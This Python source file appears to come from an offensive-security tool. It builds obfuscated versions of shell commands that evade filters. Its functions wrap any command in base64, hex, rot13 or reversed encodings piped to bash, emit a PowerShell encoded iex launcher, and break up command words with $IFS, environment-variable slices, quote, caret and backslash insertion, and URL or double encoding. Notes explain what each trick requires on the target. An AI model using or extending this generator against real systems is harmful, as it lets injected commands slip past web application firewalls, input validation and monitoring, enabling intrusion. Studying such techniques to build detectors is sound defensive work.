"""
Obfuscation / filter-bypass transformation engine.

Only two concerns are in scope:
  * obfuscating a command into an equivalent encoded or rearranged form;
  * evading naive string filters and single-pass decoders.

Every transformer takes a command string and returns a transformed string.
Nothing is ever executed - the module only builds text.
"""
from __future__ import annotations

import base64
import codecs
import hashlib
import random
import shlex
import urllib.parse
from typing import Callable, Dict, List, Optional

Transformer = Callable[[str], str]

# Encoding transforms compound quickly in chain mode (hex -> unicode -> hex ...).
# Cap the intermediate payload so a "select all + chain" request stays bounded.
MAX_CHAIN_LENGTH = 10_000

_REGISTRY: Dict[str, Transformer] = {}

NOTES: Dict[str, str] = {
    "base64": "Requires a base64 decoder on the target (base64 -d, certutil, etc.).",
    "hex": "Requires echo -e or an equivalent hex decoder on the target.",
    "rot13": "Decode with: tr 'a-z' 'n-za-m'.",
    "reverse": "Decode with: rev.",
    "tr_chars": "Decode with: tr 'b-za' 'a-z'.",
    "null_bytes": "Only effective against vulnerable C-style string handling; most HTTP stacks reject it.",
    "dollar_brace": "Brace expansion support varies by shell; verify in your test environment.",
    "unicode": "Only useful when the target decodes Unicode escapes before filtering.",
    "double_encode": "Only useful when the target decodes input more than once.",
    "ifs_short": "$IFS must be followed by a non-word character or it becomes part of a variable name.",
    "url_tab": "Only works when the server URL-decodes the input before passing it to the shell.",
    "case_tr": "Use tabs or $IFS for spaces if spaces are filtered on the target.",
    "case_bash_lower": "Use tabs or $IFS for spaces if spaces are filtered on the target.",
    "rev_subshell": "Reverse any filtered characters as well before building the payload.",
    "b64_here": "Uses a here-string instead of a pipe to avoid a filtered | character.",
    "b64_ps": "PowerShell -EncodedCommand uses UTF-16LE; iex invokes the decoded string.",
    "hex_xxd": "Requires xxd on the target for decoding.",
    "quote_insert": "Quotes are placed at random chunk boundaries but always in matching pairs (never mixed). Command names such as grep/find/cat get denser quoting than arguments. Works on Linux and Windows; placement is seeded by the command so results repeat.",
    "dollar_at_insert": "$@ expands to positional parameters (usually empty); bash only.",
    "backslash_insert": "Backslashes between word characters are ignored by bash.",
    "caret_insert": "Caret is the cmd.exe escape character; Windows only.",
    "env_slice": "Offsets depend on the target environment; verify with printenv first.",
    "env_substring": "General form ${VAR:start:length}. Find a variable containing the character with printenv, then set the offset and length for that target.",
    "pipe_alternative": "Uses a here-string plus command substitution instead of |; process substitution <() is another option. Requires bash.",
    "win_env_slice": "Offsets depend on the target user profile; verify on the target first.",
    "ps_env_index": "The character index depends on the target user profile; Windows only.",
    "ascii_shift": "Shift is +1; characters outside the printable !..} range are not covered by this tr set.",
}


def register(tech_id: str) -> Callable[[Transformer], Transformer]:
    def decorator(func: Transformer) -> Transformer:
        _REGISTRY[tech_id] = func
        return func

    return decorator


# --------------------------------------------------------------------------- #
# Helpers
# --------------------------------------------------------------------------- #
def _tokens(command: str) -> List[str]:
    return [t for t in command.split() if t]


def _shift_letters(text: str, offset: int = 1) -> str:
    out = []
    for ch in text:
        if "a" <= ch <= "z":
            out.append(chr((ord(ch) - 97 + offset) % 26 + 97))
        elif "A" <= ch <= "Z":
            out.append(chr((ord(ch) - 65 + offset) % 26 + 65))
        else:
            out.append(ch)
    return "".join(out)


def _mixed_case(text: str) -> str:
    return "".join(ch.upper() if i % 2 == 0 else ch.lower() for i, ch in enumerate(text))


def _tabs_for_spaces(text: str) -> str:
    return text.replace(" ", "\t")


def _rng_for(seed_text: str) -> random.Random:
    """Deterministic RNG so the same command yields the same payload."""
    digest = hashlib.sha256(seed_text.encode()).digest()
    return random.Random(int.from_bytes(digest[:8], "big"))


def _is_word_char(ch: str) -> bool:
    return ch.isalnum() or ch in "_./-"


def _map_word_runs(text: str, transform) -> str:
    """Apply ``transform`` to each bare word run, skipping shell syntax.

    Skipped regions: ${...} expansions, existing single/double quoted strings,
    and all metacharacters (so operators such as |, <<<, $( and ) stay legal).
    """
    out = []
    i = 0
    n = len(text)
    while i < n:
        ch = text[i]
        if ch == "$" and i + 1 < n and text[i + 1] == "{":
            end = text.find("}", i + 2)
            if end < 0:
                out.append(text[i:])
                break
            out.append(text[i : end + 1])
            i = end + 1
            continue
        if ch in ("'", '"'):
            end = i + 1
            while end < n and text[end] != ch:
                if text[end] == "\\":
                    end += 1
                end += 1
            end = min(end + 1, n)
            out.append(text[i:end])
            i = end
            continue
        if _is_word_char(ch):
            end = i
            while end < n and _is_word_char(text[end]):
                end += 1
            # A word at the start of input or after a command separator is a
            # command name (grep/find/cat); quote it more aggressively.
            prev = i - 1
            while prev >= 0 and text[prev] in " \t\n":
                prev -= 1
            is_command = prev < 0 or text[prev] in ";|&(\n"
            out.append(transform(text[i:end], f"{text}|{i}", is_command))
            i = end
            continue
        out.append(ch)
        i += 1
    return "".join(out)


def _chunks_for(word: str, rng: random.Random, command_word: bool) -> List[str]:
    """Command names get smaller chunks (denser obfuscation) than arguments."""
    chunks = []
    i = 0
    limit = 2 if command_word else 3
    while i < len(word):
        size = rng.randint(1, min(limit, len(word) - i))
        chunks.append(word[i : i + size])
        i += size
    return chunks


def _quote_word(word: str, seed: str, quote: str, command_word: bool) -> str:
    rng = _rng_for(seed + quote)
    chunks = _chunks_for(word, rng, command_word)
    chance = 0.85 if command_word else 0.65
    flags = [rng.random() < chance for _ in chunks]
    if not any(flags):
        flags[0] = True
    return "".join(
        quote + chunk + quote if flagged else chunk
        for chunk, flagged in zip(chunks, flags)
    )


def _token_word(word: str, seed: str, token: str, command_word: bool) -> str:
    rng = _rng_for(seed + token)
    chunks = _chunks_for(word, rng, command_word)
    chance = 0.8 if command_word else 0.6
    flags = [rng.random() < chance for _ in range(len(chunks) - 1)]
    if chunks and not any(flags):
        flags[0] = True
    result = chunks[0]
    for i, chunk in enumerate(chunks[1:]):
        result += (token if flags[i] else "") + chunk
    return result


def _unwrap_once(text: str):
    """Remove one layer of quotes wrapped around a ``$(...)`` expression."""
    out = []
    i = 0
    n = len(text)
    changed = False
    while i < n:
        if text[i : i + 3] == '"$(':
            changed = True
            i += 1  # drop the opening double quote
            depth = 1
            while i < n and depth:
                if text[i : i + 2] == "$(":
                    depth += 1
                    out.append("$(")
                    i += 2
                    continue
                if text[i] == ")":
                    depth -= 1
                    out.append(")")
                    i += 1
                    continue
                out.append(text[i])
                i += 1
            if i < n and text[i] == '"':
                i += 1  # drop the matching closing double quote
            continue
        out.append(text[i])
        i += 1
    return "".join(out), changed


def _unwrap_command_substitutions(text: str) -> str:
    """Normalise old ``<<< "$(...)"`` payloads to ``<<< $(...)``.

    Single quotes inside a double-quoted string are literal, so inner commands
    of an old-style here-string payload could never be quote-obfuscated.
    Nested substitutions are unwrapped one layer at a time.
    """
    if '"$(' not in text:
        return text
    result = text
    for _ in range(10):
        result, changed = _unwrap_once(result)
        if not changed:
            break
    return result


def _quote_spread(command: str, quote: str) -> str:
    """Wrap random chunks of every bare word in matching quotes."""
    command = _unwrap_command_substitutions(command)
    return _map_word_runs(
        command, lambda word, seed, is_cmd: _quote_word(word, seed, quote, is_cmd)
    )


def _token_spread(command: str, token: str) -> str:
    """Insert a shell-ignored token between random chunks of every bare word."""
    command = _unwrap_command_substitutions(command)
    return _map_word_runs(
        command, lambda word, seed, is_cmd: _token_word(word, seed, token, is_cmd)
    )


# --------------------------------------------------------------------------- #
# Command obfuscation
# --------------------------------------------------------------------------- #
@register("base64")
def _t_base64(command: str) -> str:
    encoded = base64.b64encode(command.encode()).decode()
    return f"echo {encoded} | base64 -d | bash"


@register("hex")
def _t_hex(command: str) -> str:
    encoded = "".join(f"\\x{b:02x}" for b in command.encode())
    return f"echo -e '{encoded}' | bash"


@register("rot13")
def _t_rot13(command: str) -> str:
    return f"echo '{codecs.encode(command, 'rot_13')}' | tr 'a-z' 'n-za-m' | bash"


@register("reverse")
def _t_reverse(command: str) -> str:
    return f"echo '{command[::-1]}' | rev | bash"


@register("tr_chars")
def _t_tr_chars(command: str) -> str:
    return f"echo '{_shift_letters(command, 1)}' | tr 'b-za' 'a-z' | bash"


@register("null_bytes")
def _t_null_bytes(command: str) -> str:
    return command + "%00"


@register("comments")
def _t_comments(command: str) -> str:
    return command.replace(" ", "/**/") + " #"


@register("whitespace")
def _t_whitespace(command: str) -> str:
    return command.replace(" ", "${IFS}")


@register("tab_newline")
def _t_tab_newline(command: str) -> str:
    return command.replace(" ", "\t")


@register("dollar_brace")
def _t_dollar_brace(command: str) -> str:
    toks = _tokens(command)
    if not toks:
        return command
    return "${" + toks[0] + ("," + " ".join(toks[1:]) if len(toks) > 1 else "") + "}"


@register("ifs_short")
def _t_ifs_short(command: str) -> str:
    return command.replace(" ", "$IFS")


@register("url_tab")
def _t_url_tab(command: str) -> str:
    return command.replace(" ", "%09")


@register("case_tr")
def _t_case_tr(command: str) -> str:
    mixed = _tabs_for_spaces(_mixed_case(command))
    return "$(tr \"[A-Z]\" \"[a-z]\"<<<" + shlex.quote(mixed) + ")"


@register("case_bash_lower")
def _t_case_bash_lower(command: str) -> str:
    mixed = _tabs_for_spaces(_mixed_case(command))
    return "$(__a=" + shlex.quote(mixed) + '; printf\t%s\t"${__a,,}")'


@register("rev_subshell")
def _t_rev_subshell(command: str) -> str:
    return "$(rev<<<" + shlex.quote(command[::-1]) + ")"


@register("b64_here")
def _t_b64_here(command: str) -> str:
    encoded = base64.b64encode(command.encode()).decode()
    return f"bash<<<$(base64 -d<<<{encoded})"


@register("b64_ps")
def _t_b64_ps(command: str) -> str:
    encoded = base64.b64encode(command.encode("utf-16le")).decode()
    return (
        "iex \"$([System.Text.Encoding]::Unicode.GetString("
        f"[System.Convert]::FromBase64String('{encoded}')))\""
    )


@register("hex_xxd")
def _t_hex_xxd(command: str) -> str:
    return f"bash<<<$(xxd -r -p<<<{command.encode().hex()})"


# --------------------------------------------------------------------------- #
# Filter / WAF bypass
# --------------------------------------------------------------------------- #
@register("case_switch")
def _t_case_switch(command: str) -> str:
    return "".join(
        ch.upper() if i % 2 == 0 else ch.lower()
        for i, ch in enumerate(command)
    )


@register("url_encode")
def _t_url_encode(command: str) -> str:
    return urllib.parse.quote(command, safe="")


@register("double_encode")
def _t_double_encode(command: str) -> str:
    return urllib.parse.quote(urllib.parse.quote(command, safe=""), safe="")


@register("unicode")
def _t_unicode(command: str) -> str:
    return "".join(f"\\u{ord(ch):04x}" for ch in command)


@register("hex_inject")
def _t_hex_inject(command: str) -> str:
    return "".join(f"\\x{ord(ch):02x}" if ch in " /" else ch for ch in command)


@register("newline_inject")
def _t_newline_inject(command: str) -> str:
    return command.replace(" ", "\\n")


@register("comment_inject")
def _t_comment_inject(command: str) -> str:
    return command.replace(" ", "/**/")


@register("var_expansion")
def _t_var_expansion(command: str) -> str:
    return command.replace(" ", "$u$IFS")


@register("brace_bypass")
def _t_brace_bypass(command: str) -> str:
    toks = _tokens(command)
    if not toks:
        return command
    return "{" + toks[0] + ("," + " ".join(toks[1:]) if len(toks) > 1 else "") + "}"


@register("subshell_bypass")
def _t_subshell_bypass(command: str) -> str:
    return f"({command})"


@register("quote_insert")
def _t_quote_insert(command: str) -> str:
    return _quote_spread(command, "'")


@register("double_quote_insert")
def _t_double_quote_insert(command: str) -> str:
    return _quote_spread(command, '"')


@register("dollar_at_insert")
def _t_dollar_at_insert(command: str) -> str:
    return _token_spread(command, "$@")


@register("backslash_insert")
def _t_backslash_insert(command: str) -> str:
    return _token_spread(command, "\\")


@register("caret_insert")
def _t_caret_insert(command: str) -> str:
    return _token_spread(command, "^")


@register("env_slice")
def _t_env_slice(command: str) -> str:
    return command.replace("/", "${PATH:0:1}").replace(";", "${LS_COLORS:10:1}")


@register("env_substring")
def _t_env_substring(command: str) -> str:
    """Replace filtered characters using ${VAR:start:length} extraction."""
    result = command
    for char, expression in (
        ("/", "${PWD:0:1}"),
        (";", "${LS_COLORS:10:1}"),
        (" ", "${IFS}"),
    ):
        result = result.replace(char, expression)
    return result


@register("pipe_alternative")
def _t_pipe_alternative(command: str) -> str:
    """Replace single pipes with here-strings, leaving || and quoted | alone."""
    parts = []
    current = []
    i = 0
    in_single = in_double = False
    while i < len(command):
        ch = command[i]
        if ch == "'" and not in_double:
            in_single = not in_single
        elif ch == '"' and not in_single:
            in_double = not in_double
        elif ch == "|" and not in_single and not in_double:
            if command[i : i + 2] == "||":
                current.append("||")
                i += 2
                continue
            parts.append("".join(current).strip())
            current = []
            i += 1
            continue
        current.append(ch)
        i += 1
    parts.append("".join(current).strip())
    parts = [part for part in parts if part]
    if len(parts) < 2:
        return command
    result = parts[0]
    for part in parts[1:]:
        result = f"{part} <<< $({result})"
    return result


@register("win_env_slice")
def _t_win_env_slice(command: str) -> str:
    return command.replace("/", "%HOMEPATH:~6,-11%").replace("\\", "%HOMEPATH:~6,-11%")


@register("ps_env_index")
def _t_ps_env_index(command: str) -> str:
    return command.replace("\\", "$env:HOMEPATH[0]").replace("/", "$env:HOMEPATH[0]")


@register("ascii_shift")
def _t_ascii_shift(command: str) -> str:
    shifted = "".join(chr(ord(ch) + 1) for ch in command)
    return "$(tr '!-}' '\"-~'<<<" + shlex.quote(shifted) + ")"


# --------------------------------------------------------------------------- #
# Public API
# --------------------------------------------------------------------------- #
def available_technique_ids() -> List[str]:
    return sorted(_REGISTRY)


def has_transform(tech_id: str) -> bool:
    return tech_id in _REGISTRY


def apply_transform(tech_id: str, command: str) -> str:
    transform = _REGISTRY.get(tech_id)
    if transform is None:
        return command
    try:
        return transform(command)
    except Exception:  # pragma: no cover - never break the response
        return command


def generate_obfuscated_commands(
    base_command: str,
    selected_techniques: List[str],
    chain: bool = False,
) -> List[dict]:
    """
    Build obfuscated/filter-bypass payloads for the selected techniques.

    With ``chain=False`` each technique transforms the original command.
    With ``chain=True`` each result builds on the previous one.
    """
    from .techniques import get_technique  # local import avoids a cycle

    results: List[dict] = []
    current = base_command
    chain_skipped = False

    seen = set()
    ordered_ids = [t for t in selected_techniques if not (t in seen or seen.add(t))]

    for index, tech_id in enumerate(ordered_ids):
        source = current if chain else base_command
        note = NOTES.get(tech_id, "")
        skip_note = f"Skipped: chained payload exceeded {MAX_CHAIN_LENGTH} characters."

        if chain and chain_skipped:
            output = current
            note = f"{note} {skip_note}".strip()
        else:
            output = apply_transform(tech_id, source)
            if chain and len(output) > MAX_CHAIN_LENGTH:
                chain_skipped = True
                output = current
                note = f"{note} {skip_note}".strip()
            elif len(output) > MAX_CHAIN_LENGTH * 2:
                output = output[: MAX_CHAIN_LENGTH * 2] + "..."
                note = f"{note} Output truncated for display.".strip()

        if chain:
            current = output

        meta = get_technique(tech_id) or {}
        results.append(
            {
                "id": tech_id,
                "technique": meta.get("name", tech_id),
                "category": meta.get("category", ""),
                "category_name": meta.get("category_name", ""),
                "description": meta.get("description", ""),
                "example": output,
                "notes": note,
                "platform": meta.get("platform", []),
                "difficulty": meta.get("difficulty", "easy"),
                "step": index + 1 if chain else None,
                "final": bool(chain and index == len(ordered_ids) - 1),
            }
        )

    return results


def final_payload(results: List[dict]) -> Optional[str]:
    if not results:
        return None
    return results[-1].get("example")
